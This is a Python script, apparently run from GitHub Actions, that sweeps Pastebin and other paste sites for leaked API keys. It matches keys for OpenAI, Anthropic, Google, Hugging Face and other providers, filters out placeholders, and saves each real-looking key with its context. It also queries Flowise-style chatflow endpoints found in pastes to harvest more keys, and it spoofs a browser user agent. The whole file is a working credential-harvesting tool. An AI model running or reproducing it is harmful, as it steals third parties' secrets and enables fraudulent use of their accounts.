#!/usr/bin/env python3
# i96453 v2 paste/upload-host pure-prefix sweep from GitHub-Actions cloud egress
import json, os, re, sys, time, urllib.parse
import concurrent.futures as cf
import requests

T0 = time.time()
BUDGET = 250
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
HDRS = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9"}

KEY_RE = re.compile(r"(?:sk-proj-[A-Za-z0-9_\-]{20,}|sk-ant-[A-Za-z0-9_\-]{20,}|sk-or-v1-[A-Za-z0-9_\-]{20,}|sk-[A-Za-z0-9_\-]{20,}|gsk_[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_\-]{35}|xai-[A-Za-z0-9]{20,}|r8_[A-Za-z0-9]{20,}|rk-[A-Za-z0-9]{20,}|fw_[A-Za-z0-9]{20,})")
PLACE_RE = re.compile(r"(xxxx|your[_\-]|myApiKey|placeholder|REDACTED|dummy|example|changeme|sk-1234|12345678|abcdefgh|test-?key|sk-proj-abc|sk-ant-abc|sk-\.\.\.|AIzaSyXXXX)", re.I)
PAIR_HOST_RE = re.compile(r'["\']?apiHost["\']?\s*[:=]\s*["\'](https?://[^"\'\s,}]+)["\']')
PAIR_ID_RE = re.compile(r'["\']?chatflowid["\']?\s*[:=]\s*["\']([0-9a-fA-F\-]{8,})["\']', re.I)

events = []
keys_out = []
seen_keys = set()
pairs = set()


def log(phase, url, status, n=0, note=""):
    events.append({"phase": phase, "url": url[:200], "status": status, "n": n, "note": note[:160]})
    print(phase, status, n, url[:120], note[:120], flush=True)


def get(url, timeout=20):
    try:
        return requests.get(url, headers=HDRS, timeout=timeout, allow_redirects=True)
    except Exception:
        return None


def scan_body(phase, url, body):
    if not body:
        return
    hits = []
    for m in KEY_RE.finditer(body):
        k = m.group(0)
        if PLACE_RE.search(k):
            continue
        if k in seen_keys:
            continue
        seen_keys.add(k)
        hits.append(k)
        ctx = body[max(0, m.start() - 100): m.end() + 100].replace("\n", " ").replace("\r", " ")
        keys_out.append({"key": k, "source": url, "phase": phase, "ctx": ctx[:260]})
    for m in PAIR_HOST_RE.finditer(body):
        host = m.group(1)
        seg = body[m.start(): m.start() + 600]
        mi = PAIR_ID_RE.search(seg) or PAIR_ID_RE.search(body[max(0, m.start() - 400): m.start()])
        if mi:
            pairs.add((host, mi.group(1)))
    if hits:
        events.append({"phase": phase, "url": url[:200], "status": "HIT", "n": len(hits), "note": ",".join(h[:18] for h in hits[:5])})


def save():
    with open("out_paste.jsonl", "a") as f:
        for k in keys_out:
            f.write(json.dumps(k) + "\n")
    keys_out.clear()
    with open("paste_events.jsonl", "a") as f:
        for e in events:
            f.write(json.dumps(e) + "\n")
    events.clear()


def extract_ids(html):
    ids = []
    pats = [
        r'href="/(?:raw/)?([A-Za-z0-9]{8})"',
        r'data-clipboard-text="([A-Za-z0-9]{8})"',
        r'"key"\s*:\s*"([A-Za-z0-9]{8})"',
        r'pastebin\.com/([A-Za-z0-9]{8})',
        r"/archive/(?:[a-z]+/)?([A-Za-z0-9]{8})",
    ]
    for p in pats:
        ids.extend(re.findall(p, html))
    # fallback: any 8-char token in quotes that looks random-ish
    if not ids:
        ids.extend(re.findall(r'"([A-Za-z0-9]{8})"', html))
    return list(dict.fromkeys(ids))


def phase_pastebin_archive():
    htmls = []
    for p in range(1, 13):
        if time.time() - T0 > 110:
            break
        u = "https://pastebin.com/archive" + ("" if p == 1 else f"?page={p}")
        r = get(u, 20)
        st = r.status_code if r is not None else 0
        body = r.text if r is not None else ""
        log("pb-archive", u, st, len(body))
        if st == 200 and body:
            htmls.append(body)
            if p == 1:
                with open("arch_p1.html", "w") as f:
                    f.write(body[:120000])
        if st != 200:
            break
    ids = []
    for h in htmls:
        ids.extend(extract_ids(h))
    ids = list(dict.fromkeys(ids))
    log("pb-archive", "ids", 200, len(ids), ",".join(ids[:5]))
    with open("ids_pb.txt", "w") as f:
        f.write("\n".join(ids))
    if ids:
        todo = [f"https://pastebin.com/raw/{i}" for i in ids][:400]
        done = 0
        with cf.ThreadPoolExecutor(max_workers=12) as ex:
            futs = {ex.submit(get, u, 20): u for u in todo}
            for fut in cf.as_completed(futs):
                if time.time() - T0 > BUDGET:
                    break
                u = futs[fut]
                try:
                    r = fut.result()
                except Exception:
                    continue
                done += 1
                if r is not None and r.status_code == 200 and r.text:
                    scan_body("pb-raw", u, r.text[:400000])
        log("pb-raw", "batch-done", 200, done)
    save()


def phase_probe2():
    # cheap probes of other hosts listing/search endpoints
    probes = [
        ("pastebin", "https://pastebin.com/api_scraping.php?limit=250"),
        ("pastebin", "https://pastebin.com/archive?page=2"),
        ("rentry", "https://rentry.co/recent"),
        ("hastebin", "https://hastebin.com/documents"),
        ("paste.ee", "https://paste.ee/r"),
        ("controlc", "https://controlc.com/?page=1"),
    ]
    for ph, u in probes:
        if time.time() - T0 > BUDGET - 20:
            break
        r = get(u, 15)
        st = r.status_code if r is not None else 0
        n = len(r.text) if r is not None else 0
        note = ""
        if r is not None and st == 200 and KEY_RE.search(r.text or ""):
            scan_body("probe2", u, r.text[:200000])
            note = "key-match"
        log("probe2 " + ph, u, st, n, note)
    save()


def phase_pairs():
    if not pairs:
        return
    for host, cid in list(pairs)[:20]:
        for p in ("public-chatflows", "public-chatbotConfig"):
            u = f"{host.rstrip('/')}/api/v1/{p}/{cid}"
            r = get(u, 20)
            st = r.status_code if r is not None else 0
            if r is not None and st == 200:
                scan_body("pair", u, r.text[:300000])
            log("pair", u, st, len(r.text) if r is not None else 0)
    save()


def main():
    try:
        phase_pastebin_archive()
    except Exception as e:
        log("pb-archive", "ERR", 0, 0, str(e)[:120])
    try:
        phase_probe2()
    except Exception as e:
        log("probe2", "ERR", 0, 0, str(e)[:120])
    try:
        phase_pairs()
    except Exception as e:
        log("pair", "ERR", 0, 0, str(e)[:120])
    save()
    allk = []
    if os.path.exists("out_paste.jsonl"):
        for l in open("out_paste.jsonl"):
            try:
                allk.append(json.loads(l))
            except Exception:
                pass
    with open("paste_summary.txt", "w") as f:
        f.write(f"i96453 v2 pastehost cloud-egress sweep finish {time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}\n")
        f.write(f"elapsed={time.time()-T0:.0f}s keys={len(allk)} pairs={len(pairs)}\n")
        for k in allk:
            f.write(json.dumps(k) + "\n")
        f.write("\nEVENTS\n")
        if os.path.exists("paste_events.jsonl"):
            for l in open("paste_events.jsonl"):
                f.write(l)
        if pairs:
            f.write("\nPAIRS " + json.dumps(sorted(pairs)) + "\n")


if __name__ == "__main__":
    main()
